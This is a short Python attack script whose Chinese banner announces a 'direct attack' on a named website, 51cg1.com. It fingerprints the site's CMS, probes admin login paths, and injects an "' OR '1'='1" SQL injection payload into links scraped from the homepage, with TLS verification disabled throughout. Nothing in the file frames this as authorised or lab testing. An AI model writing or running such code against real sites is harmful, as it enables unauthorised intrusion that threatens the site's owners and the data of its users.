import requests
import urllib3
urllib3.disable_warnings()

print("🎯 直接攻击 51cg1.com")
print("="*80)

try:
    print("\n[1] 测试连接...")
    r = requests.get('http://51cg1.com', timeout=10, verify=False)
    print(f"✅ 连接成功! Status: {r.status_code}")
    print(f"Server: {r.headers.get('Server', 'Unknown')}")
    print(f"Size: {len(r.text)} bytes")
    
    # 检测CMS
    if '/usr/themes/' in r.text:
        print("✅ CMS: Typecho")
    
    print("\n[2] 寻找真实后台...")
    admin_paths = ['/admin', '/admin/', '/admin.php', '/admin/login.php']
    for path in admin_paths:
        try:
            url = f'http://51cg1.com{path}'
            r2 = requests.get(url, timeout=5, allow_redirects=True, verify=False)
            if r2.status_code == 200 and 'login' in r2.text.lower():
                print(f"🔥 找到后台: {url}")
                print(f"   大小: {len(r2.text)} bytes")
        except:
            pass
    
    print("\n[3] 测试SQL注入...")
    # 从首页提取链接
    import re
    links = re.findall(r'href=["\']([^"\']*\?[^"\']*)["\']', r.text)
    if links:
        test_url = links[0] if not links[0].startswith('http') else links[0]
        if '?' in test_url:
            print(f"测试URL: {test_url}")
            sqli_url = test_url.replace('=', "=' OR '1'='1")
            try:
                r3 = requests.get(f'http://51cg1.com{sqli_url}', timeout=5, verify=False)
                if 'sql' in r3.text.lower() or 'error' in r3.text.lower():
                    print(f"⚠️  可能存在SQL注入!")
            except:
                pass
    
    print("\n[4] 完成!")
    
except Exception as e:
    print(f"❌ 错误: {e}")
